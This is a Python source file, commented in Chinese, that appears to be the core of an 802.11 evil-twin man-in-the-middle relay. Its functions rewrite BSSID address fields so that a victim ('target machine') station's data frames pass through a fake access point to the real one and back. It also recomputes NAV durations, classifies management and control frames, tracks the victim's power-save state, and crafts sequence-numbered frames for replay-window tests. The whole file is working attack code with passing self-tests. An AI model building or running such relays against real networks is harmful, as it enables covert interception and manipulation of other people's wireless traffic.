#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""relay_core.py — A3 空中中继帧层引擎（纯函数，无硬件依赖）

依据：GUIDE-A3-261120 §三/§四 + 本组审查增补（见 回复-261120-GUIDE-A3.md）

帧层事实（指导文件 §3.3 确认 + 本文件实现）：
  上行（ToDS=1）只改 A1：BSSID_fake → BSSID_real
  下行（FromDS=1）只改 A2：BSSID_real → BSSID_fake
  Duration/NAV 按方向重算；FCS 由硬件在 TX 侧追加（RX 侧已剥离）
  A-MSDU 子帧完全不动（载荷透明的实质）

链路本地帧（§四）分类终止，不进转发路径。
本模块不含任何策略：过滤内容、转发开关、ACK 策略全部由 L1 经参数注入。
"""

from __future__ import annotations

import struct

FTYPE_MGMT, FTYPE_CTRL, FTYPE_DATA = 0, 1, 2

# 802.11 控制子类型（FC >> 4 & 0xF）
CTRL_BLOCKACK_REQ = 8
CTRL_BLOCKACK = 9
CTRL_PS_POLL = 10
# 管理子类型
MGMT_ASSOC_REQ, MGMT_ASSOC_RESP = 0, 1
MGMT_REASSOC_REQ, MGMT_REASSOC_RESP = 2, 3
MGMT_PROBE_REQ, MGMT_PROBE_RESP = 4, 5
MGMT_AUTH, MGMT_DEAUTH = 11, 12
MGMT_DISASSOC = 10
MGMT_ACTION = 13

# BA Action（Category 3）
BA_CATEGORY = 3
BA_ADDBA_REQ, BA_ADDBA_RESP, BA_DELBA = 0, 1, 2

SIFS_US = 16
ACK_1MPBS_US = 0x013A & 0xFF  # 帧内 NAV 常量按指导文件：单播 2×SIFS+ACK，沿用 0x013A 经验值
NAV_UNICAST = 0x013A

# 802.11 FC 位（802.11-2020 Figure 9-4）
IEEE80211_FCTL_MOREFRAGS = 0x0400   # FC bit10
IEEE80211_FCTL_PM = 0x1000          # FC bit12 —— Power Management（★ 不是 bit10）


def _fc(frame):
    return struct.unpack_from("<H", frame, 0)[0]


def kind(frame):
    """(ftype, subtype, to_ds, from_ds) 或 None。"""
    if frame is None or len(frame) < 2:
        return None
    fc = _fc(frame)
    return (fc >> 2) & 3, (fc >> 4) & 0xF, bool(fc & 0x100), bool(fc & 0x200)


def mac_str(b: bytes) -> str:
    return ":".join(f"{x:02x}" for x in b[:6])


# ---------------------------------------------------------------------------
# §四 链路本地帧分类（终止，不转发）
# ---------------------------------------------------------------------------


def classify_link_local(frame):
    """返回分类标签（str）或 None（= 可转发）。

    标签：
      'auth' / 'assoc' / 'reassoc' / 'action' / 'action_addba' / 'action_delba'
      'blockack' / 'blockack_req' / 'ps_poll' / 'deauth' / 'disassoc' / 'probe'
    其中 deauth/disassoc 是否转发由 relay 引擎按 forward_ap_deauth 等参数决定，
    本函数只负责分类，不做策略。
    """
    k = kind(frame)
    if not k:
        return None
    ftype, sub, _to, _from = k
    if ftype == FTYPE_CTRL:
        return {CTRL_BLOCKACK_REQ: "blockack_req",
                CTRL_BLOCKACK: "blockack",
                CTRL_PS_POLL: "ps_poll"}.get(sub)
    if ftype == FTYPE_MGMT:
        if sub in (MGMT_ASSOC_REQ, MGMT_ASSOC_RESP):
            return "assoc"
        if sub in (MGMT_REASSOC_REQ, MGMT_REASSOC_RESP):
            return "reassoc"
        if sub == MGMT_AUTH:
            return "auth"
        if sub == MGMT_DEAUTH:
            return "deauth"
        if sub == MGMT_DISASSOC:
            return "disassoc"
        if sub in (MGMT_PROBE_REQ, MGMT_PROBE_RESP):
            return "probe"
        if sub == MGMT_ACTION:
            if len(frame) >= 25 and frame[24] == BA_CATEGORY:
                return {BA_ADDBA_REQ: "action_addba",
                        BA_ADDBA_RESP: "action_addba",
                        BA_DELBA: "action_delba"}.get(frame[25], "action_ba_other")
            return "action"
    return None   # 数据帧与其他：可转发


# ---------------------------------------------------------------------------
# §三 帧变换（只改 2 个字段）
# ---------------------------------------------------------------------------


def _nav_for(ra: bytes) -> bytes:
    """Duration/NAV：组播/广播=0；单播=0x013A（2×SIFS+1M ACK，经验常量）。"""
    nav = 0 if (ra and (ra[0] & 1)) else NAV_UNICAST
    return struct.pack("<H", nav)


def relay_uplink(frame: bytes, bssid_real: bytes, fcs_err: bool = False) -> bytes | None:
    """上行转发变换：靶机→伪AP 收到的 ToDS=1 数据帧 → 以 STA 身份发给真实 AP。

    只改 A1（RA）：BSSID_fake → BSSID_real；A3（DA，可能是网关或对端 MAC）不动。
    Duration 重算。其余（FC/Seq/QoS/载荷/A-MSDU 内层）原样。

    ⚠️ fcs_err=True 一律返回 None（硬闸门）：转发损坏帧会因 FCS 重算被"洗白"
    成好帧送进真实链路（分析报告 261120 §2.2-#4）。
    非数据帧或方向不符返回 None。
    """
    if fcs_err:
        return None
    k = kind(frame)
    if not k or k[0] != FTYPE_DATA or not k[2] or k[3]:
        return None
    if len(frame) < 24:
        return None
    out = bytearray(frame)
    out[4:10] = bssid_real                 # A1 = BSSID_real（唯一改写）
    out[2:4] = _nav_for(bytes(out[4:10]))  # Duration 重算（A1 必为单播 BSSID）
    return bytes(out)


def relay_downlink(frame: bytes, bssid_fake: bytes, fcs_err: bool = False) -> bytes | None:
    """下行转发变换：真实AP→我们STA 收到的 FromDS=1 数据帧 → 以伪AP 身份发给靶机。

    只改 A2（TA）：BSSID_real → BSSID_fake；A3（SA，源地址）不动。
    Duration 按 A1（RA=靶机）重算。fcs_err=True 一律 None（硬闸门，同上行）。
    """
    if fcs_err:
        return None
    k = kind(frame)
    if not k or k[0] != FTYPE_DATA or k[2] or not k[3]:
        return None
    if len(frame) < 24:
        return None
    out = bytearray(frame)
    out[10:16] = bssid_fake                # A2 = BSSID_fake（唯一改写）
    out[2:4] = _nav_for(bytes(out[4:10]))  # Duration 按 RA（靶机，单播）重算
    return bytes(out)


# ---------------------------------------------------------------------------
# §6 省电：PM 位读取与下行缓冲决策（纯逻辑）
# ---------------------------------------------------------------------------


def pm_state(frame):
    """从数据/QoS Null 帧读靶机省电位。返回 1（睡）/0（醒）/None（帧内无 PM 位）。

    PM 位在 FC **bit12**（802.11-2020 Figure 9-4；FC bit10 是 More Fragments）。
    ⚠️ 2026-11-23 修正：原实现误读 bit10(0x0400)，会把"睡着的靶机"读成醒着，
    使 GUIDE-A3 §6 的下行缓冲整条链路失效（被 frame-builders 在跨模块往返测试中发现）。
    常量见 ``IEEE80211_FCTL_PM``。
    """
    k = kind(frame)
    if not k or k[0] != FTYPE_DATA:
        return None
    return 1 if (_fc(frame) & IEEE80211_FCTL_PM) else 0


def should_flush(pm: int | None, buffered: int) -> bool:
    """下行缓冲 flush 决策：靶机醒（PM=0）且有存货 → flush。"""
    return pm == 0 and buffered > 0


# ---------------------------------------------------------------------------
# 供 A3-1（重放窗口实测）使用的帧构造：指定 Seq 的 QoS Data
# ---------------------------------------------------------------------------


def qos_data(seq: int, tid: int, ta: bytes, ra: bytes, payload: bytes = b"",
             to_ds: bool = True) -> bytes:
    """QoS Data 测试帧（A3-1 用）：FC=0x0088|方向位，Seq 写入 bytes 22-23。

    seq 是 12-bit 序列号（非移位值）；frag=0。默认 to_ds=True（STA→AP 方向，
    A1=BSSID, A2=TA, A3=DA）。
    """
    fc = 0x0088 | (0x100 if to_ds else 0)
    sctl = ((seq & 0xFFF) << 4)
    return (struct.pack("<HH", fc, 0) + ra + ta + ra
            + struct.pack("<H", sctl)
            + struct.pack("<H", tid & 0xF)
            + payload)


def seq_of(frame: bytes) -> int | None:
    """读帧的 12-bit 序列号（A3-1 结果判读用）。"""
    if frame is None or len(frame) < 24:
        return None
    return struct.unpack_from("<H", frame, 22)[0] >> 4


if __name__ == "__main__":
    # 自检：上/下行各只改一个字段
    fake = bytes.fromhex("02005e100002")
    real = bytes.fromhex("02005e100001")
    tgt = bytes.fromhex("02005e100003")
    gw = bytes.fromhex("02005e100005")

    up = qos_data(5, 0, tgt, fake, b"\xaa\xaa\x03\x00\x00\x00\x00\x00")
    fwd = relay_uplink(up, real)
    assert fwd is not None
    assert fwd[4:10] == real                      # A1 改
    assert fwd[10:16] == tgt                      # A2 不动
    assert fwd[16:22] == fake[0:6]                # A3 保持（DA=网关场景另行测）
    assert seq_of(fwd) == 5 and fwd[24:26] == b"\x00\x00"  # Seq/QoS 原样（QoS@24）

    # 上行 A3=网关 MAC 场景：A3 不动（只改 A1 的判据）
    up_gw = qos_data(6, 0, tgt, fake, b"\x00" * 8)
    up_gw = up_gw[:16] + gw + up_gw[22:]          # A3 = 网关
    fwd_gw = relay_uplink(up_gw, real)
    assert fwd_gw[16:22] == gw and fwd_gw[4:10] == real

    # 下行：AP→STA（RA=tgt, TA=real, SA=gw）
    dn = (struct.pack("<HH", 0x0208, 0) + tgt + real + gw
          + struct.pack("<H", 0x50) + b"\x01\x02")
    fwd_dn = relay_downlink(dn, fake)
    assert fwd_dn[10:16] == fake                  # A2 改
    assert fwd_dn[4:10] == tgt and fwd_dn[16:22] == gw
    print("relay_core OK")
